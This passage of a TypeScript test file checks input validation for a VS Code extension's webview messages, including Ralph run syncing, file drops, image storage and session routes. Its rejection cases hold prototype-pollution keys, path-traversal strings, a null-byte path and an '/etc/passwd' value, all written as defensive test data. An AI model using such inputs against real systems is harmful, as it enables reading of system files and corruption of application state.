          legacyRuns: {
            'manager-1': {
              ...createRalphRun(),
              config: legacyConfig,
            },
          },
        },
      })
    ).toEqual({
      type: 'ralph/sync',
      payload: {
        legacyRuns: {
          'manager-1': {
            ...createRalphRun(),
            config: { ...legacyConfig, workspaceDirectory: null },
          },
        },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: { config: { ...createRalphConfig(), iterations: 1_000 } },
      })
    ).not.toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: { config: { ...createRalphConfig(), iterations: 1_001 } },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: {
            'manager-1': {
              ...createRalphRun(),
              iterations: [{ ...createRalphRun().iterations[0], phase: 'unknown' }],
            },
          },
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: {
          config: {
            ...createRalphConfig(),
            model: { providerID: 'openai', modelID: '' },
          },
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/stop',
        payload: { managerSessionId: 'x'.repeat(513) },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: { managerSessionId: 'manager-1', model: {} },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: {
            'manager-1': { ...createRalphRun(), status: 'unknown' },
          },
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: Object.fromEntries(
            Array.from({ length: 101 }, (_, index) => [
              `manager-${index}`,
              {
                ...createRalphRun(),
                config: { ...createRalphConfig(), managerSessionId: `manager-${index}` },
              },
            ])
          ),
        },
      })
    ).toBeNull();
  });

  it('rejects reserved Ralph manager, legacy record, and nested session IDs', () => {
    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: { config: { ...createRalphConfig(), managerSessionId: 'constructor' } },
      })
    ).toBeNull();

    for (const type of ['ralph/stop', 'ralph/pause', 'ralph/resume'] as const) {
      expect(parseWebviewMessage({ type, payload: { managerSessionId: 'prototype' } })).toBeNull();
    }
    expect(
      parseWebviewMessage({
        type: 'ralph/update-model',
        payload: { managerSessionId: '__proto__', model: null },
      })
    ).toBeNull();

    const reservedRun = {
      ...createRalphRun(),
      config: { ...createRalphConfig(), managerSessionId: '__proto__' },
    };
    const legacyRuns = JSON.parse(`{"__proto__":${JSON.stringify(reservedRun)}}`) as Record<
      string,
      unknown
    >;
    expect(parseWebviewMessage({ type: 'ralph/sync', payload: { legacyRuns } })).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: {
          legacyRuns: {
            'manager-1': {
              ...createRalphRun(),
              iterations: [{ ...createRalphRun().iterations[0], childSessionId: 'constructor' }],
            },
          },
        },
      })
    ).toBeNull();
  });

  it('enforces cumulative Ralph string, node, and path-entry budgets', () => {
    const sharedPrompt = 'x'.repeat(90_000);
    const stringHeavyRuns = Object.fromEntries(
      Array.from({ length: 100 }, (_, index) => {
        const managerSessionId = `manager-${index}`;
        return [
          managerSessionId,
          {
            config: {
              ...createRalphConfig(),
              managerSessionId,
              promptTemplate: sharedPrompt,
            },
            status: 'paused',
            currentIteration: 0,
            iterations: [],
            updatedAt: 100,
          },
        ];
      })
    );
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: { legacyRuns: stringHeavyRuns },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'ralph/start',
        payload: {
          config: {
            ...createRalphConfig(),
            ignored: Array.from({ length: 100_001 }, () => null),
          },
        },
      })
    ).toBeNull();

    const filesChanged = Array.from({ length: 21 }, (_, index) => `src/file-${index}.ts`);
    const pathHeavyRun = {
      ...createRalphRun(),
      config: { ...createRalphConfig(), iterations: 1_000 },
      currentIteration: 1_000,
      iterations: Array.from({ length: 1_000 }, (_, index) => ({
        index: index + 1,
        childSessionId: `child-${index}`,
        status: 'passed',
        startedAt: 100 + index,
        endedAt: 101 + index,
        filesChanged,
        verification: {},
      })),
    };
    expect(
      parseWebviewMessage({
        type: 'ralph/sync',
        payload: { legacyRuns: { 'manager-1': pathHeavyRun } },
      })
    ).toBeNull();
  });

  it('accepts a pane side alone but rejects an invalid permission mode when present', () => {
    const type = 'config/update';
    const payload = { desktopSessionPaneSide: 'hidden' };
    expect(parseWebviewMessage({ type, payload })).toStrictEqual({ type, payload });
    expect(
      parseWebviewMessage({ type, payload: { ...payload, defaultPermissionMode: 'invalid' } })
    ).toBeNull();
    expect(parseWebviewMessage({ type, payload: { desktopSessionPaneSide: 'bottom' } })).toBeNull();
  });

  it('rejects malformed payloads for typed messages', () => {
    expect(parseWebviewMessage({ type: 'webview/focus', payload: { focused: 'yes' } })).toBeNull();
    expect(parseWebviewMessage({ type: 'providers/watch', payload: { active: 'yes' } })).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'files/search',
        payload: { requestId: 1.5, query: 'src', limit: -1 },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: {
          files: [{ name: 'note.txt', content: 'Zm9v', size: 10 * 1024 * 1024 + 1 }],
        },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({
        type: 'config/update',
        payload: {
          desktopSessionPaneSide: 'bottom',
          defaultPermissionMode: 'full',
        },
      })
    ).toBeNull();

    expect(
      parseWebviewMessage({ type: 'log', payload: { msg: 'hello', level: 'debug' } })
    ).toBeNull();
  });

  it.each([undefined, null, '1', -1, 1.5, NaN, Infinity, -Infinity, Number.MAX_SAFE_INTEGER + 1])(
    'rejects invalid workspace selection requestId %s',
    (requestId) => {
      expect(
        parseWebviewMessage({ type: 'workspace/select', payload: { path: '/repo', requestId } })
      ).toBeNull();
    }
  );

  it.each([0, 1, Number.MAX_SAFE_INTEGER])(
    'accepts workspace selection requestId %s',
    (requestId) => {
      const message = { type: 'workspace/select', payload: { path: '/repo', requestId } };
      expect(parseWebviewMessage(message)).toEqual(message);
    }
  );

  it.each([undefined, null, '', 1, 'a'.repeat(16_385)])(
    'rejects invalid workspace selection paths',
    (path) => {
      expect(
        parseWebviewMessage({ type: 'workspace/select', payload: { path, requestId: 0 } })
      ).toBeNull();
    }
  );

  it('validates workspace selection, command state, and session diff identity', () => {
    expect(parseWebviewMessage({ type: 'vscode/open-folder' })).toEqual({
      type: 'vscode/open-folder',
    });
    expect(parseWebviewMessage({ type: 'webview/reload' })).toEqual({
      type: 'webview/reload',
    });
    expect(
      parseWebviewMessage({
        type: 'workspace/select',
        payload: { path: '/repo/packages/app', requestId: 7 },
      })
    ).toEqual({ type: 'workspace/select', payload: { path: '/repo/packages/app', requestId: 7 } });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: {
          canAbort: true,
          canSwitchSessions: false,
          model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'high' },
        },
      })
    ).toEqual({
      type: 'commands/state',
      payload: {
        canAbort: true,
        canSwitchSessions: false,
        model: { providerID: 'openai', modelID: 'gpt-5.6-sol', variant: 'high' },
      },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: false, canSwitchSessions: true, model: null },
      })
    ).toEqual({
      type: 'commands/state',
      payload: { canAbort: false, canSwitchSessions: true, model: null },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: {
          canAbort: false,
          canSwitchSessions: true,
          canNavigateBack: true,
          canNavigateForward: false,
          model: null,
        },
      })
    ).toEqual({
      type: 'commands/state',
      payload: {
        canAbort: false,
        canSwitchSessions: true,
        canNavigateBack: true,
        canNavigateForward: false,
        model: null,
      },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: false, canSwitchSessions: true, canNavigateBack: 1, model: null },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: { path: 'src/app.ts', view: 'diff', sessionID: 'session-1' },
      })
    ).toEqual({
      type: 'vscode/open',
      payload: { path: 'src/app.ts', view: 'diff', sessionID: 'session-1' },
    });
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: 'yes', canSwitchSessions: false, model: null },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'commands/state',
        payload: { canAbort: false, canSwitchSessions: false, model: { providerID: 'openai' } },
      })
    ).toBeNull();
  });

  it('validates session-scoped folder openings and read-only location metadata routes', () => {
    expect(isAllowedApiRequest('GET', '/varro/session/ses_other/reference')).toBe(true);
    expect(isAllowedApiRequest('POST', '/varro/session/ses_other/reference')).toBe(true);
    expect(isAllowedApiRequest('PATCH', '/varro/session/ses_other/reference')).toBe(false);
    expect(
      isAllowedApiRequest('GET', '/varro/session/ses_other/reference?directory=%2Fother')
    ).toBe(false);
    const message = {
      type: 'vscode/open-folder',
      payload: { sessionId: 'session-1', directory: '/repo' },
    };
    expect(parseWebviewMessage(message)).toEqual(message);
    for (const payload of [
      null,
      {},
      { sessionId: '../foreign', directory: '/repo' },
      { sessionId: 'session-1' },
      { sessionId: 'session-1', directory: 42 },
    ])
      expect(parseWebviewMessage({ type: 'vscode/open-folder', payload })).toBeNull();
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/location?directory=%2Frepo')).toBe(
      true
    );
    expect(isAllowedApiRequest('POST', '/varro/session/session-1/location')).toBe(false);
    expect(isAllowedApiRequest('GET', '/varro/session/session-1/location?extra=1')).toBe(false);
  });

  it('validates and preserves selected-model visibility in command state', () => {
    for (const model of [null, { providerID: 'openai', modelID: 'gpt' }]) {
      for (const modelVisible of [false, true]) {
        const message = {
          type: 'commands/state',
          payload: { canAbort: false, canSwitchSessions: false, model, modelVisible },
        };
        expect(parseWebviewMessage(message)).toEqual(message);
      }
      expect(
        parseWebviewMessage({
          type: 'commands/state',
          payload: { canAbort: false, canSwitchSessions: false, model, modelVisible: 'yes' },
        })
      ).toBeNull();
    }
  });

  it('validates editor panel actions and routes', () => {
    expect(parseWebviewMessage({ type: 'chat/new-editor' })).toEqual({ type: 'chat/new-editor' });
    expect(
      parseWebviewMessage({
        type: 'session/open-in-editor',
        payload: { sessionId: 'session-1', title: 'Editor session' },
      })
    ).toEqual({
      type: 'session/open-in-editor',
      payload: { sessionId: 'session-1', title: 'Editor session' },
    });
    expect(
      parseWebviewMessage({
        type: 'editor/route-changed',
        payload: { route: { type: 'session', sessionId: 'session-2', title: 'Updated title' } },
      })
    ).toEqual({
      type: 'editor/route-changed',
      payload: { route: { type: 'session', sessionId: 'session-2', title: 'Updated title' } },
    });
    expect(
      parseWebviewMessage({
        type: 'editor/route-changed',
        payload: { route: { type: 'session', sessionId: '../foreign' } },
      })
    ).toBeNull();
  });

  it.each(['/repo/report #1.md', '/repo/tmp/bump/index.html', '/repo/report.HTM'])(
    'preserves the fragment separately from the file path %s',
    (path) => {
      const message = {
        type: 'vscode/open',
        payload: { path, fragment: 'example-project', exact: true },
      };
      expect(parseWebviewMessage(message)).toEqual(message);
    }
  );

  it.each([
    { path: 'report.pdf', fragment: 'example' },
    { path: 'report.html', fragment: 'invalid\u0000heading' },
    { path: 'report.md', fragment: 123 },
    { path: 'report.md', fragment: 'a'.repeat(4097) },
    { path: 'report.md', fragment: 'example', line: 10 },
  ])('rejects invalid file fragment requests: %#', (payload) => {
    expect(parseWebviewMessage({ type: 'vscode/open', payload })).toBeNull();
  });

  it('preserves file-reference ranges and session scope', () => {
    const message = {
      type: 'vscode/open',
      payload: {
        path: 'models/file.py',
        line: 710,
        endLine: 744,
        sessionID: 'nested-session',
        directory: '/repo/packages/app',
      },
    };
    expect(parseWebviewMessage(message)).toEqual(message);
  });

  it.each([
    { endLine: 10 },
    { line: 0, endLine: 10 },
    { line: 10, endLine: 9 },
    { line: 10, endLine: 10.5 },
    { line: 10, endLine: '20' },
    { line: 10, endLine: Number.MAX_SAFE_INTEGER + 1 },
  ])('rejects invalid file-reference range %j', (range) => {
    expect(
      parseWebviewMessage({ type: 'vscode/open', payload: { path: 'file.py', ...range } })
    ).toBeNull();
  });

  it('preserves the exact session directory for native diff requests', () => {
    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: {
          path: 'src/app.ts',
          view: 'diff',
          sessionID: 'nested-session',
          directory: '/repo/packages/app',
        },
      })
    ).toEqual({
      type: 'vscode/open',
      payload: {
        path: 'src/app.ts',
        view: 'diff',
        sessionID: 'nested-session',
        directory: '/repo/packages/app',
      },
    });
  });

  it('validates dropped-content encoding, declared sizes, and aggregate limits', () => {
    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: { files: [{ name: 'note.txt', content: 'aGVsbG8=', size: 5 }] },
      })
    ).toEqual({
      type: 'files/drop-content',
      payload: { files: [{ name: 'note.txt', content: 'aGVsbG8=', size: 5 }] },
    });

    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: { files: [{ name: 'note.txt', content: 'aGVsbG8=', size: 4 }] },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: { files: [{ name: 'note.txt', content: '!!!!', size: 3 }] },
      })
    ).toBeNull();

    const threeMiB = Buffer.alloc(3 * 1024 * 1024).toString('base64');
    expect(
      parseWebviewMessage({
        type: 'files/drop-content',
        payload: {
          files: Array.from({ length: 17 }, (_, index) => ({
            name: `part-${index}.bin`,
            content: threeMiB,
            size: 3 * 1024 * 1024,
          })),
        },
      })
    ).toBeNull();
  });

  it('preserves copied folder metadata, including empty folders', () => {
    for (const files of [[], [{ name: 'nested/note.txt', content: 'QQ==', size: 1 }]]) {
      const message = {
        type: 'files/drop-content',
        payload: { files, directory: { name: 'external', directories: ['nested', 'empty'] } },
      };
      expect(parseWebviewMessage(message)).toEqual(message);
    }
  });

  it.each(['../outside', '/absolute', 'C:\\outside', 'nested/../outside'])(
    'rejects unsafe folder file and directory paths: %s',
    (path) => {
      expect(
        parseWebviewMessage({
          type: 'files/drop-content',
          payload: {
            files: [{ name: path, content: 'QQ==', size: 1 }],
            directory: { name: 'root', directories: [] },
          },
        })
      ).toBeNull();
      expect(
        parseWebviewMessage({
          type: 'files/drop-content',
          payload: { files: [], directory: { name: 'root', directories: [path] } },
        })
      ).toBeNull();
    }
  );

  it('rejects malformed and unbounded copied folder metadata', () => {
    for (const directory of [
      null,
      {},
      { name: '../outside', directories: [] },
      { name: 'root', directories: [1] },
      { name: 'root', directories: Array.from({ length: 201 }, (_, i) => `${i}`) },
    ]) {
      expect(
        parseWebviewMessage({ type: 'files/drop-content', payload: { files: [], directory } })
      ).toBeNull();
    }
  });

  it('validates delegated image storage and release messages', () => {
    expect(
      parseWebviewMessage({
        type: 'images/store',
        payload: { id: 'image-1', name: 'image.png', content: 'YQ==', size: 1 },
      })
    ).toEqual({
      type: 'images/store',
      payload: { id: 'image-1', name: 'image.png', content: 'YQ==', size: 1 },
    });
    expect(
      parseWebviewMessage({
        type: 'images/release',
        payload: { paths: ['/tmp/image.png'], deferred: true, sessionId: 'session-1' },
      })
    ).toEqual({
      type: 'images/release',
      payload: { paths: ['/tmp/image.png'], deferred: true, sessionId: 'session-1' },
    });
    expect(
      parseWebviewMessage({
        type: 'images/store',
        payload: { id: 'image-1', name: 'image.png', content: 'YQ==', size: 2 },
      })
    ).toBeNull();
  });

  it('validates composer image persistence messages', () => {
    const message = {
      type: 'composer/images-update',
      payload: {
        images: [
          {
            id: 'image-1',
            url: 'data:image/png;base64,AA==',
            mime: 'image/png',
            filename: 'image.png',
            size: 1,
            contextFile: {
              path: '/tmp/varro/image.png',
              relativePath: 'image.png',
              type: 'file',
            },
          },
        ],
      },
    };

    expect(parseWebviewMessage(message)).toEqual(message);
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: { images: Array.from({ length: 6 }, () => message.payload.images[0]) },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: { images: [null] },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: {
          images: [
            {
              ...message.payload.images[0],
              contextFile: { path: '/tmp/image.png', relativePath: '', type: 'file' },
            },
          ],
        },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'composer/images-update',
        payload: {
          images: [
            {
              ...message.payload.images[0],
              contextFile: {
                path: '/tmp/image.png\0escape',
                relativePath: 'image.png',
                type: 'file',
              },
            },
          ],
        },
      })
    ).toBeNull();
  });

  it('accepts known message shapes from newer webview versions by ignoring extra fields', () => {
    expect(
      parseWebviewMessage({
        type: 'ready',
        version: '999',
        payload: { unsupported: true },
      })
    ).toEqual({ type: 'ready' });

    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        version: '2',
        payload: {
          path: '/repo/src/app.ts',
          line: 12,
          kind: 'file',
          view: 'diff',
          requestId: 19,
          column: 7,
          selection: { startLine: 12, endLine: 14 },
        },
      })
    ).toEqual({
      type: 'vscode/open',
      payload: {
        path: '/repo/src/app.ts',
        line: 12,
        kind: 'file',
        view: 'diff',
        requestId: 19,
      },
    });

    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: { path: '/repo/src/app.ts', view: 'editor' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'vscode/open',
        payload: { path: '/repo/src/app.ts', requestId: 'bad' },
      })
    ).toBeNull();
  });

  it('parses a ready document identity and rejects malformed identities', () => {
    expect(parseWebviewMessage({ type: 'ready', payload: { documentId: 7 } })).toEqual({
      type: 'ready',
      payload: { documentId: 7 },
    });
    expect(parseWebviewMessage({ type: 'ready', payload: { documentId: '7' } })).toBeNull();
    expect(
      parseWebviewMessage({ type: 'ready', payload: { documentId: 7, instanceId: 'window-2' } })
    ).toEqual({ type: 'ready', payload: { documentId: 7, instanceId: 'window-2' } });
    for (const instanceId of ['', 7, null]) {
      expect(
        parseWebviewMessage({ type: 'ready', payload: { documentId: 7, instanceId } })
      ).toBeNull();
    }
  });

  it('rejects malformed URLs and unsafe path traversal in helper guards', () => {
    expect(isAllowedExternalUrl('not a url')).toBe(false);
    expect(isAllowedApiRequest('GET', '/session/../message')).toBe(false);
    expect(isAllowedApiRequest('POST', '/mcp/%2F/connect')).toBe(false);
  });
});

describe('parseWebviewMessage protocol coverage', () => {
  const entries = Object.entries(VALID_WEBVIEW_MESSAGES) as Array<
    [WebviewMessage['type'], WebviewMessage]
  >;

  it('has a fixture for every accepted message type', () => {
    expect(entries.map(([type]) => type).toSorted()).toEqual(
      Object.keys(WEBVIEW_MESSAGE_TYPES).toSorted()
    );
  });

  for (const [type, message] of entries) {
    it(`accepts a well-formed ${type}`, () => {
      // Round-trips through a structured clone the way the real bridge does,
      // so a fixture cannot accidentally pass by object identity.
      expect(parseWebviewMessage(structuredClone(message))).toEqual(message);
    });
  }

  /**
   * Types whose payload is optional by design. Most also tolerate garbage,
   * but an invalid folder target must not fall back to the folder picker. Listing
   * them explicitly means a type cannot quietly join the set later.
   */
  const OPTIONAL_PAYLOAD_TYPES = new Set<WebviewMessage['type']>([
    'ready',
    'context/request',
    'providers/refresh',
    'providers/auth-changed',
    'terminal-selection/clear',
    'files/clear',
    'files/pick',
    'webview/reload',
    'vscode/open-folder',
    'vscode/show-output',
    'schedules/open',
    'chat/new-editor',
    'chat/new-window',
    'vscode/open-settings',
    'server/restart',
    'promptCache/sync',
  ]);
  const GARBAGE_PAYLOAD_TYPES = new Set<WebviewMessage['type']>(
    [...OPTIONAL_PAYLOAD_TYPES].filter((type) => type !== 'vscode/open-folder')
  );

  it('tolerates a garbage payload only for the types that opt into it', () => {
    const tolerant = Object.keys(WEBVIEW_MESSAGE_TYPES).filter((type) =>
      [null, 'string', 42, true, []].some(
        (payload) => parseWebviewMessage({ type, payload }) !== null
      )
    );
    expect(tolerant.toSorted()).toEqual([...GARBAGE_PAYLOAD_TYPES].toSorted());
  });

  for (const [type] of entries) {
    if (GARBAGE_PAYLOAD_TYPES.has(type)) continue;
    it(`rejects ${type} with a non-object payload`, () => {
      for (const payload of [null, 'string', 42, true, []]) {
        expect(parseWebviewMessage({ type, payload })).toBeNull();
      }
      if (OPTIONAL_PAYLOAD_TYPES.has(type)) expect(parseWebviewMessage({ type })).toEqual({ type });
      else expect(parseWebviewMessage({ type })).toBeNull();
    });
  }
});

describe('parseWebviewMessage rejection paths', () => {
  it('accepts only a boolean window-theme preference', () => {
    expect(
      parseWebviewMessage({ type: 'window-chat-theme/set-reversed', payload: { reversed: false } })
    ).toEqual({
      type: 'window-chat-theme/set-reversed',
      payload: { reversed: false },
    });
    expect(
      parseWebviewMessage({ type: 'window-chat-theme/set-reversed', payload: { reversed: 'true' } })
    ).toBeNull();
  });
  it('rejects files/drop with unusable or oversized path lists', () => {
    expect(parseWebviewMessage({ type: 'files/drop', payload: { paths: '/a.ts' } })).toBeNull();
    expect(
      parseWebviewMessage({ type: 'files/drop', payload: { paths: ['/a.ts', 7] } })
    ).toBeNull();
    expect(parseWebviewMessage({ type: 'files/drop', payload: { paths: [''] } })).toBeNull();
    expect(
      parseWebviewMessage({ type: 'files/drop', payload: { paths: ['a'.repeat(4097)] } })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'files/drop',
        payload: { paths: Array.from({ length: 101 }, (_, index) => `/f${String(index)}.ts`) },
      })
    ).toBeNull();
  });

  it('accepts files/drop at the path-count boundary', () => {
    const paths = Array.from({ length: 100 }, (_, index) => `/f${String(index)}.ts`);
    expect(parseWebviewMessage({ type: 'files/drop', payload: { paths } })).toEqual({
      type: 'files/drop',
      payload: { paths },
    });
  });

  it('rejects file/read and files/remove without a usable path', () => {
    for (const type of ['file/read', 'files/remove'] as const) {
      expect(parseWebviewMessage({ type, payload: {} })).toBeNull();
      expect(parseWebviewMessage({ type, payload: { path: '' } })).toBeNull();
      expect(parseWebviewMessage({ type, payload: { path: 12 } })).toBeNull();
      expect(parseWebviewMessage({ type, payload: { path: 'a'.repeat(4097) } })).toBeNull();
    }
  });

  it('keeps file/read and files/remove as distinct types', () => {
    expect(parseWebviewMessage({ type: 'file/read', payload: { path: '/a.ts' } })).toEqual({
      type: 'file/read',
      payload: { path: '/a.ts' },
    });
    expect(parseWebviewMessage({ type: 'files/remove', payload: { path: '/a.ts' } })).toEqual({
      type: 'files/remove',
      payload: { path: '/a.ts' },
    });
  });

  it('rejects pdfs/store whose declared size disagrees with its base64 content', () => {
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: 'pdf-1', name: 'a.pdf', content: 'YQ==', size: 99 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: '', name: 'a.pdf', content: 'YQ==', size: 1 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: 'pdf-1', name: '', content: 'YQ==', size: 1 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'pdfs/store',
        payload: { id: 'pdf-1', name: 'a.pdf', content: 'YQ==', size: 1.5 },
      })
    ).toBeNull();
  });

  it('rejects queued-messages/release without a positive integer lease', () => {
    const base = { itemId: 'queued-1', sessionId: 'session-1' };
    expect(parseWebviewMessage({ type: 'queued-messages/release', payload: base })).toBeNull();
    for (const lease of [0, -1, 1.5, '4', Number.NaN]) {
      expect(
        parseWebviewMessage({ type: 'queued-messages/release', payload: { ...base, lease } })
      ).toBeNull();
    }
    expect(
      parseWebviewMessage({
        type: 'queued-messages/release',
        payload: { itemId: '', sessionId: 'session-1', lease: 4 },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'queued-messages/release',
        payload: { itemId: 'queued-1', sessionId: '', lease: 4 },
      })
    ).toBeNull();
  });

  it('requires session-plan-state/update to carry at least one tracked field', () => {
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1', skippedAt: Number.POSITIVE_INFINITY },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1', agent: '   ' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-plan-state/update',
        payload: { sessionId: 'session-1', skippedAt: null },
      })
    ).toEqual({
      type: 'session-plan-state/update',
      payload: { sessionId: 'session-1', skippedAt: null },
    });
  });

  it('preserves bounded agent selection acknowledgements', () => {
    const message = {
      type: 'session-plan-state/update',
      payload: { sessionId: 'session-1', agent: 'build', selectionId: 'selection-4' },
    };
    expect(parseWebviewMessage(message)).toEqual(message);
    for (const selectionId of ['', 'x'.repeat(129), 4, null]) {
      expect(
        parseWebviewMessage({ ...message, payload: { ...message.payload, selectionId } })
      ).toBeNull();
    }
  });

  it('rejects invalid shared read timestamps', () => {
    for (const seenAt of [-1, NaN, Infinity, '100', null, undefined]) {
      expect(
        parseWebviewMessage({
          type: 'session-read-state/update',
          payload: { sessionId: 'chat', seenAt },
        })
      ).toBeNull();
    }
    expect(
      parseWebviewMessage({
        type: 'session-read-state/update',
        payload: { sessionId: '', seenAt: 100 },
      })
    ).toBeNull();
  });

  it('parses bounded session unread state updates', () => {
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'completed', unread: true, markerAt: 123 },
      })
    ).toEqual({
      type: 'session-unread-state/update',
      payload: { sessionId: 'session-1', kind: 'completed', unread: true, markerAt: 123 },
    });
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'unknown', unread: true },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'plan-ready', unread: 'yes' },
      })
    ).toBeNull();
    expect(
      parseWebviewMessage({
        type: 'session-unread-state/update',
        payload: { sessionId: 'session-1', kind: 'completed', unread: true, markerAt: NaN },
      })
    ).toBeNull();
  });

  it('rejects log messages without a message or with an unknown level', () => {
    expect(parseWebviewMessage({ type: 'log', payload: { msg: '' } })).toBeNull();
    expect(parseWebviewMessage({ type: 'log', payload: { msg: 'hi', level: 'debug' } })).toBeNull();
    expect(parseWebviewMessage({ type: 'log', payload: { msg: 'hi' } })).toEqual({
      type: 'log',
      payload: { msg: 'hi' },
    });
  });

  it('drops payloads supplied for payload-free message types', () => {
    expect(parseWebviewMessage({ type: 'files/clear', payload: { path: '/etc/passwd' } })).toEqual({
      type: 'files/clear',
    });
    expect(parseWebviewMessage({ type: 'files/pick', payload: { anything: true } })).toEqual({
      type: 'files/pick',
    });
    expect(parseWebviewMessage({ type: 'context/request', payload: 42 })).toEqual({
      type: 'context/request',
    });
  });

  it('bounds oversized legacy model preferences during migration', () => {
    const oversized = 'x'.repeat(4_097);
    const parsed = parseWebviewMessage({
      type: 'model-preferences/migrate',
      payload: {
        modelVariantSelections: { valid: 'high', oversized },
        providerOrder: ['openai', oversized],
        modelOrder: ['openai:gpt-5', oversized],
        hiddenProviders: ['openai', oversized],
        hiddenModels: Array.from({ length: 10_001 }, (_, index) => `provider/model-${index}`),
        addedModels: [],
        pinnedModels: [],
        modelDisplayNames: { valid: 'Valid', [oversized]: 'Invalid' },
      },
    });

    expect(parsed).toEqual({
      type: 'model-preferences/migrate',
      payload: expect.objectContaining({
        modelVariantSelections: { valid: 'high' },
        hiddenProviders: ['openai'],
        hiddenModels: expect.any(Array),
        modelDisplayNames: { valid: 'Valid' },
      }),
    });
    if (parsed?.type === 'model-preferences/migrate') {
      expect(parsed.payload.hiddenModels).toHaveLength(10_000);
    }
  });
});

it('accepts bounded prompt cache history samples and rejects malformed ones', () => {
  const sample = { providerID: 'openai', modelID: 'gpt-6.2-sol', at: 1, gapMs: 600_000, hit: true };
  const parse = (samples: unknown[], sessionId = 'ses_1') =>
    parseWebviewMessage({ type: 'promptCache/samples', payload: { sessionId, samples } });
  expect(parse([sample])).toEqual({
    type: 'promptCache/samples',
    payload: { sessionId: 'ses_1', samples: [sample] },
  });
  expect(parse([{ ...sample, gapMs: 0 }])).toBeNull();
  expect(parse([{ ...sample, hit: 'yes' }])).toBeNull();
  expect(parse([{ ...sample, providerID: '' }])).toBeNull();
  expect(parse([sample], '../etc')).toBeNull();
  expect(parse(Array.from({ length: MAX_PROMPT_CACHE_SAMPLES + 1 }, () => sample))).toBeNull();
});
